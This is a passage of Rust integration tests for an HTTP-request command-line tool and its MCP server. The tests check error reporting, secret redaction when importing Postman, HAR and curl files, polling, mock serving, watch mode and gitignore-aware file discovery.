        assert_eq!(envelope["context"]["file"], "broken.http");
        assert_eq!(envelope["context"]["line"], 1);
        assert_eq!(content_text(call), call["structuredContent"]);
    }

    // Per-request missing variables and transport failures stay in the successful
    // run JSON document, with no resolved secret values leaked anywhere.
    let missing_call = &responses[&4]["result"];
    assert_eq!(missing_call["isError"], false, "{missing_call}");
    assert_eq!(
        content_text(missing_call),
        missing_call["structuredContent"]
    );
    let missing_doc = content_text(missing_call);
    assert_eq!(missing_doc["summary"]["failed"], 1);
    assert!(
        missing_doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("missing variable `mcp_missing`"),
        "{missing_doc}"
    );

    let transport_call = &responses[&5]["result"];
    assert_eq!(transport_call["isError"], false, "{transport_call}");
    assert_eq!(
        content_text(transport_call),
        transport_call["structuredContent"]
    );
    let transport_doc = content_text(transport_call);
    assert_eq!(transport_doc["summary"]["failed"], 1);
    assert!(
        transport_doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("request failed:"),
        "{transport_doc}"
    );

    for (id, tool, code, argument, fragment) in [
        (
            6,
            "list_requests",
            "usage",
            "pattern",
            "invalid glob pattern",
        ),
        (
            7,
            "run_requests",
            "no_match",
            "pattern",
            "no .http files match",
        ),
        (
            8,
            "run_requests",
            "usage",
            "body_limit",
            "invalid body limit",
        ),
        (
            9,
            "run_requests",
            "usage",
            "timeout",
            "invalid arguments for tool",
        ),
        (
            10,
            "run_requests",
            "usage",
            "session",
            "invalid arguments for tool",
        ),
        (
            11,
            "run_requests",
            "usage",
            "config",
            "is outside the server root",
        ),
        (
            12,
            "run_requests",
            "usage",
            "env_file",
            "is outside the server root",
        ),
        (
            13,
            "run_requests",
            "usage",
            "cacert",
            "is outside the server root",
        ),
        (
            14,
            "run_requests",
            "usage",
            "session",
            "invalid session name",
        ),
        (
            15,
            "run_requests",
            "no_match",
            "tags",
            "no requests match selection",
        ),
        (
            16,
            "run_requests",
            "no_match",
            "request",
            "no requests match selection",
        ),
    ] {
        let call = &responses[&id]["result"];
        assert_eq!(call["isError"], true, "{call}");
        let envelope = &call["structuredContent"]["error"];
        assert_eq!(envelope["code"], code, "{call}");
        let message = envelope["message"].as_str().unwrap();
        assert!(message.contains(fragment), "{call}");
        assert_eq!(envelope["context"]["tool"], tool, "{call}");
        assert_eq!(envelope["context"]["argument"], argument, "{call}");
        assert_eq!(content_text(call), call["structuredContent"]);
    }

    for (id, expected_file) in [(11, outside_config), (12, outside_env), (13, outside_ca)] {
        let call = &responses[&id]["result"];
        assert_eq!(
            call["structuredContent"]["error"]["context"]["file"], expected_file,
            "{call}"
        );
    }
    let schema_type_call = &responses[&9]["result"];
    let schema_type_message = schema_type_call["structuredContent"]["error"]["message"]
        .as_str()
        .unwrap();
    assert!(
        schema_type_message.contains("\"***\""),
        "{schema_type_call}"
    );
    let schema_backtick_call = &responses[&10]["result"];
    let schema_backtick_message = schema_backtick_call["structuredContent"]["error"]["message"]
        .as_str()
        .unwrap();
    assert!(
        schema_backtick_message.contains("`***`"),
        "{schema_backtick_call}"
    );

    for marker in [
        missing_marker,
        transport_marker,
        glob_marker,
        no_match_marker,
        body_limit_marker,
        schema_type_marker,
        schema_backtick_marker,
        session_marker,
        tag_selection_marker,
        request_selection_marker,
    ] {
        assert!(
            !stdout_text.contains(marker),
            "leaked {marker}: {stdout_text}"
        );
        assert!(
            !stderr_text.contains(marker),
            "leaked {marker}: {stderr_text}"
        );
    }
}

#[test]
fn import_openapi_postman_and_har_generate_usable_http_without_copying_secrets() {
    let dir = TestDir::new("import");
    let spec = r#"
openapi: 3.0.3
info:
  title: Health
  version: "1"
servers:
  - url: http://localhost:9999
paths:
  /health:
    get:
      operationId: health
      responses:
        "200":
          description: ok
"#;
    fs::write(dir.path.join("spec.yaml"), spec).unwrap();

    // stdout output and --out output both produce parseable, listable files.
    let out = suzi(&dir.path, &["import", "openapi", "spec.yaml"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let imported = stdout(&out);
    assert!(imported.contains("@base = http://localhost:9999"));
    assert!(imported.contains("GET {{base}}/health"));
    assert!(imported.contains("# @assert status == 200"));

    let out = suzi(
        &dir.path,
        &["import", "openapi", "spec.yaml", "--out", "out"],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let written = Path::new("out").join("spec.http");
    assert!(stdout(&out).contains(&written.display().to_string()));
    let generated = fs::read_to_string(dir.path.join("out/spec.http")).unwrap();
    assert_eq!(generated, imported);

    let out = suzi(&dir.path, &["list", "out/spec.http"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(stdout(&out).contains("health"));
    let out = suzi(&dir.path, &["run", "--dry-run", "out/spec.http"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));

    // Existing output files are never overwritten.
    let out = suzi(
        &dir.path,
        &["import", "openapi", "spec.yaml", "--out", "out"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stderr(&out).contains("already exists"), "{}", stderr(&out));
    assert_eq!(
        fs::read_to_string(dir.path.join("out/spec.http")).unwrap(),
        imported
    );

    // Postman: hardcoded secrets become placeholders and never reach stdout.
    let postman = r#"{
        "info": {"name": "Pets", "schema": "https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},
        "variable": [{"key": "baseUrl", "value": "http://localhost:9999"}],
        "item": [{
            "name": "Create pet",
            "request": {
                "method": "POST",
                "url": "{{baseUrl}}/pets?api_key=hardcoded-query-secret-111",
                "header": [{"key": "Authorization", "value": "Bearer hardcoded-header-secret-222"}],
                "body": {"mode": "raw", "raw": "{\"name\":\"Rex\",\"password\":\"hardcoded-body-secret-333\"}", "options": {"raw": {"language": "json"}}}
            }
        }]
    }"#;
    fs::write(dir.path.join("pets.json"), postman).unwrap();
    let out = suzi(
        &dir.path,
        &["import", "postman", "pets.json", "--out", "out"],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let postman_http = fs::read_to_string(dir.path.join("out/pets.http")).unwrap();
    assert!(postman_http.contains("{{secret:API_KEY}}"));
    assert!(postman_http.contains("{{secret:PASSWORD}}"));
    assert!(postman_http.contains("{{secret:"));
    for secret in [
        "hardcoded-query-secret-111",
        "hardcoded-header-secret-222",
        "hardcoded-body-secret-333",
    ] {
        assert!(!postman_http.contains(secret), "leaked sensitive data");
        assert!(!stdout(&out).contains(secret), "leaked sensitive data");
        assert!(!stderr(&out).contains(secret), "leaked sensitive data");
    }
    let out = suzi(&dir.path, &["list", "out/pets.http"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));

    // HAR: sanitized request remains listable and warnings go to stderr.
    let har = r#"{
        "log": {"entries": [{
            "request": {
                "method": "GET",
                "url": "https://user:hardcoded-pass-444@api.example.com/items?access_token=hardcoded-token-555&q=hello",
                "headers": [
                    {"name": "Authorization", "value": "Bearer hardcoded-har-secret-666"},
                    {"name": "Cookie", "value": "session=hardcoded-cookie-777"}
                ],
                "cookies": [{"name": "session", "value": "hardcoded-cookie-777"}]
            },
            "response": {"status": 204}
        }]}
    }"#;
    fs::write(dir.path.join("archive.har"), har).unwrap();
    let out = suzi(&dir.path, &["import", "har", "archive.har"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let har_http = stdout(&out);
    assert!(har_http.contains("assert status == 204"));
    assert!(stderr(&out).contains("warning:"), "{}", stderr(&out));
    for secret in [
        "hardcoded-pass-444",
        "hardcoded-token-555",
        "hardcoded-har-secret-666",
        "hardcoded-cookie-777",
    ] {
        assert!(!har_http.contains(secret), "leaked sensitive data");
        assert!(!stderr(&out).contains(secret), "leaked sensitive data");
    }

    // Structured errors use code=config and command=import.
    fs::write(dir.path.join("bad.json"), "{not json").unwrap();
    let out = suzi(
        &dir.path,
        &["import", "openapi", "bad.json", "--error-json"],
    );
    assert_eq!(out.status.code(), Some(2));
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1);
    assert_eq!(envelopes[0]["error"]["code"], "config");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "import");
}

#[test]
fn closed_stdout_pipe_exits_cleanly() {
    let dir = TestDir::new("brokenpipe");
    let mut many = String::new();
    for i in 0..600 {
        many.push_str(&format!(
            "# @name req-{i}\nGET https://example.invalid/path?pad={}\n###\n",
            "y".repeat(120)
        ));
    }
    fs::write(dir.path.join("many.http"), many).unwrap();
    let mut child = suzi_command(
        dir.path(),
        &["list", "many.http", "--json", "--detailed"],
        &[],
    )
    .stdin(Stdio::null())
    .stdout(Stdio::piped())
    .stderr(Stdio::piped())
    .spawn()
    .unwrap();
    thread::sleep(Duration::from_millis(100));
    drop(child.stdout.take());
    let out = child.wait_with_output().unwrap();
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        out.stderr.is_empty(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
}

#[test]
fn closed_stdout_pipe_preserves_failed_run_exit_and_error_json() {
    let dir = TestDir::new("brokenpipe-run");
    let mut many = String::new();
    for i in 0..600 {
        many.push_str(&format!(
            "# @name req-{i}\nGET http://127.0.0.1:1/{{{{missing_var_{i}}}}}\n###\n"
        ));
    }
    fs::write(dir.path.join("many.http"), many).unwrap();
    let mut child = suzi_command(
        dir.path(),
        &["--error-json", "run", "many.http", "--dry-run", "--json"],
        &[],
    )
    .stdin(Stdio::null())
    .stdout(Stdio::piped())
    .stderr(Stdio::piped())
    .spawn()
    .unwrap();
    thread::sleep(Duration::from_millis(100));
    drop(child.stdout.take());
    let out = child.wait_with_output().unwrap();
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("\"command\":\"run\""), "stderr: {err}");
}

struct KillOnDrop(Child);

impl Drop for KillOnDrop {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

fn json_reply(status: u16, body: &str) -> ScriptReply {
    delayed_response(status, body, 0)
}

#[test]
fn poll_repeats_until_assertions_pass_and_captures_only_the_final_response() {
    let dir = TestDir::new("poll-pass");
    let server = ScriptServer::start(vec![
        ScriptReply::Close,
        json_reply(202, r#"{"state":"queued","id":"early"}"#),
        json_reply(200, r#"{"state":"running","id":"mid"}"#),
        json_reply(200, r#"{"state":"done","id":"final"}"#),
        json_reply(200, "{}"),
    ]);
    dir.write(
        "a.http",
        &format!(
            "@base = {}\n# @name job\n# @poll 10 interval=1ms\n# @assert status == 200\n# @assert jsonpath $.state == done\n# @capture id = jsonpath $.id\nGET {{{{base}}}}/job\n###\n# @name next\nGET {{{{base}}}}/next/{{{{id}}}}\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "a.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "{}", stdout(&out));
    assert_eq!(server.connection_count(), 5);
    assert_eq!(server.requests()[4].target, "/next/final");
}

#[test]
fn poll_exhaustion_reports_last_response_and_dry_run_sends_nothing() {
    let dir = TestDir::new("poll-fail");
    let server = ScriptServer::start(vec![
        json_reply(200, r#"{"n":1}"#),
        json_reply(200, r#"{"n":2}"#),
        json_reply(200, r#"{"n":3}"#),
        json_reply(200, r#"{"n":4}"#),
    ]);
    dir.write(
        "a.http",
        &format!(
            "# @poll 3 interval=1ms\n# @assert jsonpath $.n == 4\nGET {}/n\n",
            server.base()
        ),
    );
    let dry = suzi(dir.path(), &["run", "a.http", "--dry-run"]);
    assert_eq!(dry.status.code(), Some(0));
    assert_eq!(server.connection_count(), 0);
    let out = suzi(dir.path(), &["run", "a.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(server.connection_count(), 3);
    assert_eq!(json(&out)["results"][0]["assertions"][0]["actual"], "3");
}

#[test]
fn poll_parse_errors_exit_2() {
    let dir = TestDir::new("poll-parse");
    for (directives, expected) in [
        ("# @poll 5", "requires at least one @assert"),
        ("# @assert status == 200\n# @poll 1", "malformed @poll"),
        ("# @assert status == 200\n# @poll 101", "malformed @poll"),
        (
            "# @assert status == 200\n# @poll 5 interval=61s",
            "malformed @poll",
        ),
        (
            "# @assert status == 200\n# @poll 5 every=1s",
            "malformed @poll",
        ),
        (
            "# @assert status == 200\n# @poll 5\n# @poll 5",
            "duplicate @poll",
        ),
        (
            "# @assert status == 200\n# @poll 5\n# @stream",
            "cannot be combined",
        ),
        (
            "# @assert status == 200\n# @poll 5\n# @download x",
            "cannot be combined",
        ),
    ] {
        dir.write(
            "a.http",
            &format!("{directives}\nGET http://127.0.0.1:1/\n"),
        );
        let out = suzi(dir.path(), &["run", "a.http"]);
        assert_eq!(out.status.code(), Some(2), "{directives}");
        assert!(
            stderr(&out).contains(expected),
            "{directives}: {}",
            stderr(&out)
        );
    }
}

#[test]
fn var_overrides_beat_file_and_env_but_not_captures() {
    let dir = TestDir::new("var");
    let server = TestServer::start();
    dir.write(
        "a.http",
        "@base = http://127.0.0.1:1\n# @name login\n# @capture other = jsonpath $.other\nPOST {{base}}/login\n###\n# @name me\nGET {{base}}/me?p={{plain}}&o={{other}}\n",
    );
    let base = format!("base={}", server.base());
    let out = suzi_with_env(
        dir.path(),
        &[
            "run",
            "a.http",
            "--var",
            &base,
            "--var",
            "plain=a=b",
            "--var",
            "other=cli",
        ],
        &[("plain", "from-env")],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "{}{}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(server.requests()[1].target, "/me?p=a=b&o=unknown-cred-777");

    let bad = suzi(dir.path(), &["run", "a.http", "--var", "1bad=hunter2"]);
    assert_eq!(bad.status.code(), Some(2));
    assert!(stderr(&bad).contains("variable name must match"));
}

#[test]
fn run_and_list_read_http_source_from_stdin() {
    let dir = TestDir::new("stdin");
    let server = TestServer::start();
    dir.write("payload.json", r#"{"from":"file"}"#);
    let source = format!(
        "# @name adhoc\n# @assert status == 200\n# @body-file payload.json\nPOST {}/login\n",
        server.base()
    );
    let out = suzi_piped(dir.path(), &["run", "-", "--json"], &source);
    assert_eq!(
        out.status.code(),
        Some(0),
        "{}{}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(json(&out)["results"][0]["file"], "stdin.http");
    assert_eq!(server.requests()[0].body, r#"{"from":"file"}"#);

    let listed = suzi_piped(dir.path(), &["list", "-", "--json"], &source);
    assert_eq!(json(&listed)[0]["name"], "adhoc");
    let bad = suzi_piped(dir.path(), &["run", "-"], "get lower\n");
    assert_eq!(bad.status.code(), Some(2));
    assert!(stderr(&bad).contains("stdin.http:1"), "{}", stderr(&bad));
    let watch = suzi_piped(dir.path(), &["run", "-", "--watch"], &source);
    assert_eq!(watch.status.code(), Some(2));
}

#[test]
fn import_curl_strips_credentials_and_runs() {
    let dir = TestDir::new("import-curl");
    let server = TestServer::start();
    let command = format!(
        "curl -s '{}/login?api_key=qk-leak-1' -H 'Authorization: Bearer tk-leak-2' -b 'sid=ck-leak-3' \\\n  --json '{{\"user\":\"me\",\"password\":\"pw-leak-4\"}}' && curl -u me:pw-leak-5 -F note=hi {}/me",
        server.base(),
        server.base()
    );
    let out = suzi_piped(dir.path(), &["import", "curl", "-"], &command);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let source = stdout(&out);
    assert!(
        !format!("{source}{}", stderr(&out)).contains("-leak-"),
        "{source}"
    );
    for expected in [
        "POST ",
        "Authorization: Bearer {{secret:AUTHORIZATION}}",
        "Cookie: {{secret:COOKIE}}",
        "{{secret:PASSWORD}}",
        "Content-Type: application/json",
        "# @auth basic user=me password={{secret:BASIC_AUTH_PASSWORD}}",
        "# @form-field note=hi",
    ] {
        assert!(
            source.contains(expected),
            "missing {expected:?} in {source}"
        );
    }
    dir.write("imported.http", &source);
    let run = suzi_with_env(
        dir.path(),
        &["run", "imported.http"],
        &[
            ("SUZI_SECRET_API_KEY", "k-value-1"),
            ("SUZI_SECRET_AUTHORIZATION", "k-value-2"),
            ("SUZI_SECRET_COOKIE", "sid=k-value-3"),
            ("SUZI_SECRET_PASSWORD", "k-value-4"),
            ("SUZI_SECRET_BASIC_AUTH_PASSWORD", "k-value-5"),
        ],
    );
    assert_eq!(
        run.status.code(),
        Some(0),
        "{}{}",
        stdout(&run),
        stderr(&run)
    );
    let sent = server.requests();
    assert_eq!(sent[0].target, "/login?api_key=k-value-1");
    assert!(sent[0].body.contains("k-value-4"));
    assert!(sent[1].headers["content-type"].starts_with("multipart/form-data"));

    // A user with an empty password is commonly an API key.
    let command = format!("curl -u key-leak-6: {}/me", server.base());
    let out = suzi_piped(dir.path(), &["import", "curl", "-"], &command);
    let source = stdout(&out);
    assert!(!format!("{source}{}", stderr(&out)).contains("-leak-"));
    dir.write("key.http", &source);
    suzi_with_env(
        dir.path(),
        &["run", "key.http"],
        &[("SUZI_SECRET_BASIC_AUTH_USER", "k-value-6")],
    );
    let sent = server.requests();
    assert_eq!(
        sent.last().unwrap().headers["authorization"],
        format!("Basic {}", STANDARD.encode("k-value-6:"))
    );

    let empty = suzi_piped(dir.path(), &["import", "curl", "-"], "echo hi\n");
    assert_eq!(empty.status.code(), Some(2));
}

#[test]
fn mock_serves_recorded_fixtures_on_loopback() {
    let dir = TestDir::new("mock");
    let server = TestServer::start();
    dir.write(
        "a.http",
        "# @name login\n# @assert status == 200\n# @assert jsonpath $.other == unknown-cred-777\nPOST {{base}}/login?x=1\n",
    );
    let live = format!("base={}", server.base());
    let recorded = suzi(
        dir.path(),
        &["run", "a.http", "--var", &live, "--record", "fixtures"],
    );
    assert_eq!(recorded.status.code(), Some(0), "{}", stderr(&recorded));

    let mut child = KillOnDrop(spawn_suzi_with_env(dir.path(), &["mock", "fixtures"], &[]));
    let mut line = String::new();
    BufReader::new(child.0.stdout.take().unwrap())
        .read_line(&mut line)
        .unwrap();
    let base = line.trim().to_string();
    assert!(base.starts_with("http://127.0.0.1:"), "{base}");
    let addr = &base[7..];
    let mocked = suzi(
        dir.path(),
        &["run", "a.http", "--var", &format!("base={base}")],
    );
    assert_eq!(mocked.status.code(), Some(0), "{}", stdout(&mocked));
    assert_eq!(server.request_count(), 1);
    let get = |path: &str, host: &str| {
        let request = format!("GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n");
        http_call(addr, &request).0
    };
    assert_eq!(get("/missing", addr), 404);
    assert_eq!(get("/login", addr), 405);
    assert_eq!(get("/login", "evil.example"), 403);

    dir.write("empty/readme.txt", "x");
    let empty = suzi(dir.path(), &["mock", "empty"]);
    assert_eq!(empty.status.code(), Some(2));
    assert!(stderr(&empty).contains("no fixtures found"));
}

#[test]
fn watch_reruns_after_a_file_changes() {
    let dir = TestDir::new("watch");
    dir.write("a.http", "# @name first\nGET http://127.0.0.1:1/\n");
    let mut child = KillOnDrop(spawn_suzi_with_env(
        dir.path(),
        &["run", ".", "--dry-run", "--json", "--watch"],
        &[],
    ));
    let (tx, rx) = mpsc::channel();
    let reader = BufReader::new(child.0.stdout.take().unwrap());
    thread::spawn(move || {
        for line in reader.lines().map_while(Result::ok) {
            let _ = tx.send(line);
        }
    });
    let first = rx.recv_timeout(Duration::from_secs(10));
    dir.write("b.http", "# @name second\nGET http://127.0.0.1:1/\n");
    assert!(!first.unwrap().contains("second"));
    // A run may start between creating the file and writing it, so an earlier rerun can miss it.
    let deadline = Instant::now() + Duration::from_secs(10);
    let mut rerun = String::new();
    while !rerun.contains("second") {
        rerun = rx
            .recv_timeout(deadline.saturating_duration_since(Instant::now()))
            .expect("no rerun included the new file");
    }
}

#[test]
fn mcp_runs_inline_source_with_vars_and_exposes_schema() {
    let dir = TestDir::new("mcp-inline");
    let server = TestServer::start();
    let call = |id: i64, name: &str, arguments: Value| serde_json::json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
    let source = "# @assert status == 200\nGET {{base}}/me\n";
    let vars = serde_json::json!({"base": server.base()});
    let input = [
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "t", "version": "0"}}}),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        call(2, "run_requests", serde_json::json!({"source": source, "vars": vars})),
        call(3, "run_requests", serde_json::json!({"source": "POST {{base}}/login\n", "vars": vars})),
        call(4, "run_requests", serde_json::json!({"source": source, "pattern": "*.http"})),
        call(5, "run_requests", serde_json::json!({"source": source, "vars": {"bad-name": "x"}})),
        call(6, "get_schema", serde_json::json!({})),
    ]
    .iter()
    .map(|message| format!("{message}\n"))
    .collect::<String>();
    let (status, out, err) = run_mcp_session(&dir, &[], &input);
    assert_eq!(status.code(), Some(0), "{err}");
    let responses = parse_mcp_responses(&out, &err);
    let result = |id: i64| &responses[&id]["result"];
    assert_eq!(result(2)["isError"], false, "{}", result(2));
    assert_eq!(result(2)["structuredContent"]["summary"]["passed"], 1);
    for id in [3, 4, 5] {
        assert_eq!(result(id)["isError"], true, "{}", result(id));
    }
    assert!(result(3).to_string().contains("allow_mutating"));
    assert_eq!(server.request_count(), 1);
    assert_eq!(result(6)["structuredContent"]["schema_version"], 1);
    assert!(result(6).to_string().contains("# @poll"));
}

#[test]
fn unasserted_responses_are_marked_and_fail_on_status_is_opt_in() {
    let dir = TestDir::new("unasserted");
    let server = TestServer::start();
    let base = format!("base={}", server.base());
    dir.write(
        "a.http",
        "\
# @name broken
GET {{base}}/status/500
###
# @name missing
GET {{base}}/status/404
###
# @name fine
GET {{base}}/status/200
###
# @name expected
# @assert status == 500
GET {{base}}/status/500
",
    );
    let run = |extra: &[&str]| {
        let mut args = vec!["run", "a.http", "--var", &base];
        args.extend(extra);
        suzi(dir.path(), &args)
    };

    // Default: same verdicts and exit code as before, but the gap is visible everywhere.
    let human = run(&["--junit", "r.xml"]);
    assert_eq!(human.status.code(), Some(0), "{}", stderr(&human));
    let text = stdout(&human);
    for (name, status, unasserted) in [
        ("broken", 500, true),
        ("missing", 404, true),
        ("fine", 200, true),
        ("expected", 500, false),
    ] {
        let line = text
            .lines()
            .find(|line| line.starts_with(&format!("PASS  {name}  {status}  ")))
            .unwrap_or_else(|| panic!("no line for {name}: {text}"));
        assert_eq!(line.ends_with("ms  (unasserted)"), unasserted, "{line}");
    }
    let xml = fs::read_to_string(dir.path().join("r.xml")).unwrap();
    assert_eq!(xml.matches("<system-out>unasserted").count(), 3, "{xml}");
    assert!(!xml.contains("<failure"), "{xml}");
    let doc = json(&run(&["--json", "--record", "fixtures"]));
    for index in 0..3 {
        assert_eq!(doc["results"][index]["unasserted"], true);
    }
    assert!(doc["results"][3].get("unasserted").is_none());

    // Opt-in: only unasserted 4xx/5xx fail, live and replayed.
    let live = run(&[
        "--json",
        "--fail-on-status",
        "--error-json",
        "--junit",
        "f.xml",
    ]);
    let replayed = run(&[
        "--json",
        "--fail-on-status",
        "--error-json",
        "--replay",
        "fixtures",
    ]);
    for out in [&live, &replayed] {
        assert_eq!(out.status.code(), Some(1), "{}", stderr(out));
        let doc = json(out);
        assert_eq!(
            doc["summary"],
            serde_json::json!({"total": 4, "passed": 2, "failed": 2})
        );
        let error = doc["results"][0]["error"].as_str().unwrap();
        assert!(error.starts_with("unexpected status 500 "), "{error}");
        assert!(doc["results"][2]["error"].is_null());
        assert!(doc["results"][3]["error"].is_null());
        let envelopes = error_envelopes(out);
        assert_eq!(envelopes.len(), 2);
        assert_eq!(envelopes[0]["error"]["code"], "assertion");
        assert_eq!(envelopes[1]["error"]["context"]["request"], "missing");
    }
    let xml = fs::read_to_string(dir.path().join("f.xml")).unwrap();
    assert_eq!(
        xml.matches("<failure message=\"request error: unexpected status ")
            .count(),
        2
    );

    let stopped = json(&run(&["--json", "--fail-on-status", "--fail-fast"]));
    assert_eq!(stopped["results"].as_array().unwrap().len(), 1);

    // No response, so there is nothing to mark or fail.
    let dry = run(&["--json", "--fail-on-status", "--dry-run"]);
    assert_eq!(dry.status.code(), Some(0));
    assert!(!stdout(&dry).contains("unasserted"));
    let refused = suzi_piped(
        dir.path(),
        &["run", "-", "--json"],
        "GET http://127.0.0.1:1/\n",
    );
    assert!(json(&refused)["results"][0].get("unasserted").is_none());
}

#[test]
fn mcp_fail_on_status_fails_unasserted_errors() {
    let dir = TestDir::new("mcp-fail-on-status");
    let server = TestServer::start();
    let source = format!("GET {}/status/503\n", server.base());
    let call = |id: i64, arguments: Value| serde_json::json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": "run_requests", "arguments": arguments}});
    let input = [
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "t", "version": "0"}}}),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        call(2, serde_json::json!({"source": source})),
        call(3, serde_json::json!({"source": source, "fail_on_status": true})),
    ]
    .iter()
    .map(|message| format!("{message}\n"))
    .collect::<String>();
    let (_, out, err) = run_mcp_session(&dir, &[], &input);
    let responses = parse_mcp_responses(&out, &err);
    for (id, failed) in [(2, 0), (3, 1)] {
        let doc = &responses[&id]["result"]["structuredContent"];
        assert_eq!(doc["results"][0]["unasserted"], true, "{doc}");
        assert_eq!(doc["summary"]["failed"], failed, "{doc}");
    }
}

/// Listed file paths, for checking which files directory discovery found.
fn listed_files(dir: &Path, args: &[&str]) -> Vec<String> {
    let mut full = vec!["list", "--json"];
    full.extend(args);
    let out = suzi(dir, &full);
    assert_eq!(out.status.code(), Some(0), "{args:?}: {}", stderr(&out));
    json(&out)
        .as_array()
        .unwrap()
        .iter()
        .map(|item| item["file"].as_str().unwrap().to_string())
        .collect()
}

fn write_ignored_tree(dir: &TestDir) {
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    dir.write(".gitignore", "/generated/\nscratch.http\n");
    dir.write("api/.gitignore", "local/\n");
    for path in [
        "a.http",
        "api/b.http",
        "api/local/ignored.http",
        "api/node_modules/dep/nested.http",
        "generated/sub/gen.http",
        "node_modules/pkg/dep.http",
        "scratch.http",
        "target/debug/built.http",
        ".hidden/h.http",
        ".visible-file.http",
    ] {
        dir.write(path, "GET http://127.0.0.1:1/\n");
    }
}

#[test]
fn directory_discovery_skips_dependency_hidden_and_gitignored_paths() {
    let dir = TestDir::new("discovery");
    write_ignored_tree(&dir);
    let found = [".visible-file.http", "a.http", "api/b.http"];
    let all = [
        ".hidden/h.http",
        ".visible-file.http",
        "a.http",
        "api/b.http",
        "api/local/ignored.http",
        "api/node_modules/dep/nested.http",
        "generated/sub/gen.http",
        "node_modules/pkg/dep.http",
        "scratch.http",
        "target/debug/built.http",
    ];
    assert_eq!(listed_files(dir.path(), &[]), found);
    assert_eq!(listed_files(dir.path(), &["--no-ignore"]), all);
    let run_count = |args: &[&str]| {
        let mut full = vec!["run", ".", "--dry-run", "--json"];
        full.extend(args);
        json(&suzi(dir.path(), &full))["summary"]["total"].clone()
    };
    assert_eq!(run_count(&[]), found.len());
    assert_eq!(run_count(&["--no-ignore"]), all.len());

    // Naming a file or starting folder always works, including below an ignored folder.
    for (path, expected) in [
        ("scratch.http", "scratch.http"),
        ("node_modules/pkg/dep.http", "node_modules/pkg/dep.http"),
        ("node_modules", "node_modules/pkg/dep.http"),
        ("target", "target/debug/built.http"),
        (".hidden", ".hidden/h.http"),
        ("generated", "generated/sub/gen.http"),
        ("generated/sub", "generated/sub/gen.http"),
    ] {
        assert_eq!(listed_files(dir.path(), &[path]), [expected], "{path}");
    }
    // Rules from parent folders still apply when starting in a subfolder.
    dir.write("api/scratch.http", "GET http://127.0.0.1:1/\n");
    assert_eq!(listed_files(&dir.path().join("api"), &[]), ["b.http"]);
}

#[test]
fn gitignore_applies_only_inside_a_git_repository() {
    let dir = TestDir::new("discovery-nogit");
    write_ignored_tree(&dir);
    fs::remove_dir_all(dir.path().join(".git")).unwrap();
    assert_eq!(
        listed_files(dir.path(), &[]),
        [
            ".visible-file.http",
            "a.http",
            "api/b.http",
            "api/local/ignored.http",
            "generated/sub/gen.http",
            "scratch.http",
        ]
    );
}

#[test]
fn empty_directory_error_mentions_no_ignore_only_when_files_were_skipped() {
    let dir = TestDir::new("discovery-empty");
    dir.write("node_modules/pkg/dep.http", "GET http://127.0.0.1:1/\n");
    fs::create_dir_all(dir.path().join("empty")).unwrap();
    for command in ["run", "list"] {
        let out = suzi(dir.path(), &[command, "."]);
        assert_eq!(out.status.code(), Some(2));
        assert!(
            stderr(&out).contains("no .http files found in directory `.`; "),
            "{}",
            stderr(&out)
        );
        assert!(stderr(&out).contains("--no-ignore"), "{}", stderr(&out));
        let empty = suzi(dir.path(), &[command, "empty"]);
        assert_eq!(empty.status.code(), Some(2));
        assert!(
            !stderr(&empty).contains("--no-ignore"),
            "{}",
            stderr(&empty)
        );
    }
}

#[test]
fn mcp_default_pattern_skips_ignored_folders_but_named_ones_match() {
    let dir = TestDir::new("mcp-discovery");
    write_ignored_tree(&dir);
    #[cfg(unix)]
    let outside = TestDir::new("mcp-discovery-outside");
    #[cfg(unix)]
    symlink(
        outside.write("out.http", "GET http://127.0.0.1:1/\n"),
        dir.path().join("out.http"),
    )
    .unwrap();
    let call = |id: i64, name: &str, arguments: Value| serde_json::json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
    let input = [
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "t", "version": "0"}}}),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        call(2, "describe_requests", serde_json::json!({})),
